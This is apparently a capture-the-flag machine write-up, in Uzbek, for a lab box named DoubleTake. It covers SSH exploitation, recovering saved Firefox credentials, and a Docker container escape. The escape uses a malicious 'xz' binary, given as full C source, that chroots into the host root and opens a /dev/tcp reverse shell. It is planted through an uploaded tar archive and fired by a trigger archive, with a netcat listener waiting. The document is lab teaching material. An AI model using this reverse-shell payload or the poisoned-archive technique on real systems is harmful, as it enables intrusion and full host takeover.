# DoubleTake

# 🖥️ DoubleTake — Machine Write-up

## 📌 Machine Information

| Ma'lumot | Qiymat |
| --- | --- |
| Machine Name | DoubleTake |
| Author | Yusupov Sardor |
| Date | 22.12.2026 |
| Difficulty | Ko'rsatilmagan |
| OS | Alpine Linux |
| Target IP | 10.129.10.67 |
| Initial Access | SSH |
| Privilege Escalation | Docker vulnerability |
| Final Privilege | root |

---

# 1. Reconnaissance — Initial Scanning

Birinchi navbatda target mashinada ochiq portlarni aniqlash uchun Nmap ishlatildi.

### Nmap Scan

```
nmap -sC -sV 10.129.10.67
```

### Natijalar

| Port | Service | Version |
| --- | --- | --- |
| 22/tcp | SSH | OpenSSH 10.6 |
| 80/tcp | HTTP | nginx 1.29.0 |

**Muhim kuzatuv:**

- 22-port — SSH xizmati.
- 80-port — Web server.
- SSH versiyasi OpenSSH 10.6 ekanligi aniqlandi.

Keyingi izlanishlarda SSH bilan bog'liq CVE-2026-123158 zaifligi topildi.

---

# 2. Initial Access — SSH Exploitation

## 2.1. Exploitni yuklab olish

GitHub'dan exploit repository yuklab olindi.

```
git clone https://github.com/halilkirazkaya/CVE-2026-123158.git

cd CVE-2026-123158
```

## 2.2. Exploitni ishga tushirish

```
python3 exploit.py -host <Machine-IP>
```

Natijada username haqida ma'lumot olindi.

## 2.3. SSH orqali ulanish

Keyingi bosqichda SSH autentifikatsiyasidagi zaiflikdan foydalanildi.

SSH password so'ralganda 256 baytdan uzun matn kiritish kerak edi.

300 ta `A` harfini yaratish:

```
python3 -c "print('A'*300)"
```

SSH orqali ulanish:

```
ssh <username>@10.129.10.67
```

Password so'ralganda generatsiya qilingan 300 ta `A` kiritildi.

**Natija:** SSH orqali tizimga kirish amalga oshirildi.

---

# 3. Credential Discovery — Firefox Credentials

Initial access'dan keyin foydalanuvchining home directory papkasi tekshirildi.

```
pwd
ls -la
```

Firefox profiliga tegishli fayllar aniqlandi.

### Muhim fayl

```
cat .mozilla/firefox/zentara.default/logins.json
```

`logins.json` — Firefox saqlagan login ma'lumotlarini o'z ichiga oluvchi JSON fayl.

Uning ichida Base64 formatida kodlangan username va password ma'lumotlari topildi.

### Base64 decoding

Topilgan qiymatni decode qilish:

```
echo '<BASE64_VALUE>' | base64 -d
```

**Natija:** Username va password aniqlandi.

> Eslatma: Base64 encryption emas, encoding hisoblanadi. Shuning uchun uni maxfiylik mexanizmi deb hisoblash mumkin emas.
> 

---

# 4. SSH — User Access

Topilgan credential ma'lumotlari yordamida SSH orqali boshqa foydalanuvchi sifatida tizimga kirildi.

```
ssh <username>@10.129.10.67
```

### User flag

```
ls -la
cat user.txt
```

**Natija:** `user.txt` topildi.

Shu bilan initial access va user-level access bosqichlari yakunlandi.

---

# 5. Enumeration — Privilege Escalation

Keyingi maqsad root huquqini olish edi.

Birinchi navbatda 80-portdagi web application tekshirildi.

## 5.1. Web Application

Brauzer orqali:

```
http://10.129.10.67
```

Saytda login panel mavjud edi.

Oldin aniqlangan `bob` foydalanuvchisi yordamida tizimga kirildi.

## 5.2. Status Directory

Web application ichida quyidagi endpoint tekshirildi:

```
/status
```

Status sahifasida quyidagi ma'lumotlar ko'rindi:

| Component | Version |
| --- | --- |
| Docker | 29.5.0 |

Docker versiyasi va deployment mexanizmi keyingi privilege escalation uchun muhim bo'ldi.

---

# 6. Privilege Escalation — Docker Exploitation

## 6.1. Zaiflikning mohiyati

Status sahifasida Docker 29.5.0 versiyasi aniqlandi.

Ushbu mashinada Docker bilan bog'liq zaif deployment jarayonidan foydalanib, container'dan host tizimiga o'tish maqsad qilindi.

Asosiy g'oya:

1. Maxsus `xz` nomli executable yaratish.
2. Uni `.tar` arxiv ichida `/usr/bin/xz` yo'liga joylashtirish.
3. Deployment mexanizmi orqali arxivni yuklash.
4. Trigger arxivi yordamida `xz` executable ishlashiga sabab bo'lish.
5. Host tizimiga reverse shell olish.

## 6.2. Zararli xz dasturini yaratish

Bu fayl Kali mashinasida yaratiladi.

```
nano xz.c
```

### C Source Code

```
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>

int main(int argc, char *argv[]) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");

    execl("/bin/bash", "bash", "-c",
    "bash -i >& /dev/tcp/<KALI_IP>/1234 0>&1", NULL);

    return 1;
}
```

`<KALI_IP>` o'rniga Kali VPN IP manzilini yozish kerak.

VPN IP'ni aniqlash:

```
ifconfig tun0
```

### Kodning vazifasi

| Funksiya | Vazifasi |
| --- | --- |
| `mount()` | `/proc` filesystem'ini mount qiladi |
| `chroot()` | Process root directory'sini o'zgartiradi |
| `chdir()` | Joriy directory'ni `/` qiladi |
| `execl()` | Bash process'ini ishga tushiradi |
| `/dev/tcp/` | Kali listener'iga reverse connection ochadi |

**Muhim tushuncha:** `/proc/1/root` orqali host tizimining root filesystem'iga murojaat qilish ko'zda tutilgan.

## 6.3. Compile qilish

Statik executable yaratish:

```
gcc -static -o xz xz.c
```

Agar kerakli development kutubxonalari mavjud bo'lmasa:

```
sudo apt install -y libc6-dev gcc
```

Faylni tekshirish:

```
file xz
```

Kutilayotgan natija:

```
ELF ... statically linked
```

Static linking executable'ning kerakli kutubxonalarni o'zi bilan olib yurishiga yordam beradi.

---

# 7. TAR Archive Preparation

Endi `xz` faylini kerakli directory structure ichiga joylashtirish kerak.

### 7.1. Directory yaratish

```
mkdir -p pkg/usr/bin
```

### 7.2. Executable'ni joylashtirish

```
cp xz pkg/usr/bin/xz
```

### 7.3. TAR arxiv yaratish

```
cd pkg
tar cf ../pwn.tar usr/bin/xz
cd ..
```

Tekshirish:

```
ls -la pwn.tar
```

**Natija:** `pwn.tar` tayyor bo'ldi.

Arxiv ichidagi faylning yo'li:

```
usr/bin/xz
```

---

# 8. Listener Setup

Kali mashinasida boshqa terminal ochiladi.

Reverse shell ulanishini kutish uchun:

```
nc -lnvp 1234
```

Bu yerda:

- `nc` — Netcat.
- `-l` — Listening mode.
- `-n` — DNS resolution qilmaslik.
- `-v` — Verbose output.
- `-p 1234` — 1234-portda kutish.

Listener trigger ishlatilishidan oldin ishga tushirilishi kerak.

---

# 9. Deploy — Uploading Archives

Web application'ga `bob` foydalanuvchisi orqali kiriladi.

Keyin:

```
Deploy → Files
```

bo'limiga o'tiladi.

### 9.1. Birinchi arxivni yuklash

Tayyorlangan `pwn.tar` fayli Deploy bo'limiga yuklanadi.

**Muhim:** Birinchi arxivni yuklashning o'zi reverse shell ochmaydi.

Buning uchun ikkinchi arxiv — trigger kerak.

## 9.2. Trigger yaratish

Kali terminalida:

```
echo pwn > trigger
```

Trigger faylini `.tar.xz` formatiga o'tkazish:

```
tar cf - trigger | xz > pwn_trigger.tar.xz
```

Tekshirish:

```
ls -la pwn_trigger.tar.xz
```

### 9.3. Trigger arxivini yuklash

`pwn_trigger.tar.xz` fayli ham Deploy bo'limi orqali yuklanadi.

Bu jarayon birinchi arxivdagi maxsus `xz` executable ishlashiga sabab bo'lishi ko'zda tutilgan.

---

# 10. Root Access — Final Result

Trigger yuklanishidan oldin Kali'dagi Netcat listener ishlab turgan bo'lishi kerak.

```
nc -lnvp 1234
```

Trigger ishlagandan keyin reverse shell ulanishi keldi.

### Root huquqini tekshirish

```
whoami
```

Natija:

```
root
```

<u>**Root access muvaffaqiyatli qo'lga kiritildi.**</u>

---

# 11. Attack Chain — Umumiy Workflow

```
Nmap Scanning
      |
      v
Open Ports: 22, 80
      |
      v
SSH CVE Exploitation
      |
      v
Initial SSH Access
      |
      v
Firefox logins.json
      |
      v
Base64 Credential Decoding
      |
      v
SSH as bob
      |
      v
User Flag
      |
      v
Web Application Enumeration
      |
      v
/status
      |
      v
Docker 29.5.0
      |
      v
Malicious xz Executable
      |
      v
TAR Archive Preparation
      |
      v
Deploy pwn.tar
      |
      v
Deploy Trigger Archive
      |
      v
Reverse Shell
      |
      v
ROOT
```

---

# 12. Key Takeaways — O'rganilgan tushunchalar

| Tushuncha | Nimani o'rgandim? |
| --- | --- |
| Nmap | Ochiq port va service versiyalarini aniqlash |
| CVE | Ma'lum zaifliklarni identifikatsiya qilish |
| SSH | Remote authentication va shell access |
| Base64 | Encoding va decoding |
| Firefox | Saqlangan credential fayllarini tahlil qilish |
| JSON | Strukturali ma'lumotlarni o'qish |
| Docker | Container va host o'rtasidagi farq |
| C | Linux system call'lari bilan ishlash |
| Static Linking | Mustaqil executable yaratish |
| TAR | Directory structure bilan arxiv yaratish |
| xz | Compression utility va uning ishlash mexanizmi |
| Netcat | Reverse shell uchun listener |
| chroot | Process uchun root filesystem'ni o'zgartirish |
| Reverse Shell | Target'dan attacker tomon shell ulanishi |

---

# 13. Questions for Self-Study

Bu savollar mashinani shunchaki yechish emas, uning ichki mexanizmini tushunish uchun.

- [ ]  
    
    SSH'dagi 256 baytdan uzun password qanday qilib zaiflikni trigger qildi?
    
- [ ]  
    
    `logins.json` ichida credential qanday saqlanadi?
    
- [ ]  
    
    Base64 va Encryption o'rtasidagi farq nima?
    
- [ ]  
    
    Firefox'dagi credential'lar nima uchun himoyasiz qolgan?
    
- [ ]  
    
    Docker Container va Host o'rtasida qanday farq bor?
    
- [ ]  
    
    `/proc/1/root` nimani anglatadi?
    
- [ ]  
    
    `chroot()` qanday ishlaydi?
    
- [ ]  
    
    Static executable nima va nima uchun kerak?
    
- [ ]  
    
    TAR arxiv ichidagi directory structure nima uchun muhim?
    
- [ ]  
    
    Birinchi arxiv va trigger arxivi o'rtasidagi farq nima?
    
- [ ]  
    
    Reverse shell qanday ishlaydi?
    
- [ ]  
    
    Nima sababdan yakunda root huquqi olindi?
    

---

**Final Status:** Root Access Obtained ✓

**Machine:** DoubleTake

**Completed:** 22.12.2026